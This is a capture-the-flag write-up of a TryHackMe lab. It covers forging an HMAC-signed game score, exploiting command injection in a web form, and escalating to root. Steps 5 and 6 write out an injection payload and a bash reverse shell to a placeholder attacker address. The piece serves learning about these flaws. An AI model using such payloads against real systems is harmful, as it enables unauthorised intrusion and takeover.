# THM - Advent of Cyber 2026 Side Quest 1: The Unwinnable Game
Category: Web Exploitation / Linux Privilege Escalation
Difficulty: Medium

Tools Used

* nmap
* curl
* openssl
* bash reverse shell

Steps

1. Scanned the target: `nmap -sV -A <IP>` — found SSH (22) and a Flask/Werkzeug app on port 31337 ("Cypher Creek Ransom Portal").
2. Pulled the game's client-side JS (`/static/game.js`) and found the HMAC signing secret hardcoded in plaintext.
3. Skipped playing the game entirely — computed `HMAC-SHA256(secret, score)` with `openssl dgst -sha256 -hmac`, then POSTed a forged `{score, sig}` to `/api/score`, using a cookie jar to persist the session.
4. Server returned `won: true`. Hitting `/vault` with the same session cookie revealed flag 1 and a "file recovery" form.
5. Found the recovery feature passed a `household` parameter straight into a shell command — confirmed OS command injection with `household=x; cat ...`.
6. Got an interactive foothold: `household=x; bash -c "bash -i >& /dev/tcp/<attacker_ip>/1337 0>&1"`.
7. Checked `.bash_history` as the low-priv user — found a trail leading to `/opt/cypher-stream/keygen.py`, which deterministically derives an `operator` password from `hostname + hardcoded_salt` via SHA-256.
8. Ran `keygen.py` on-box to get the password, then `su operator`.
9. Found a root-owned maintenance process that executed anything dropped into a directory the operator user could write to. Dropped a script there, waited for pickup, got root.

What I Learned

* Client-side "security" (HMAC secrets, score validation) is worthless once the secret ships to the browser.
* Shell history is a goldmine in post-exploitation — check it before anything else.
* A "secret" deterministically derived from a public value (hostname) isn't a secret.
* Any "execute whatever's in this directory" automation is a direct privesc path the moment a lower-privileged account can write to that directory.
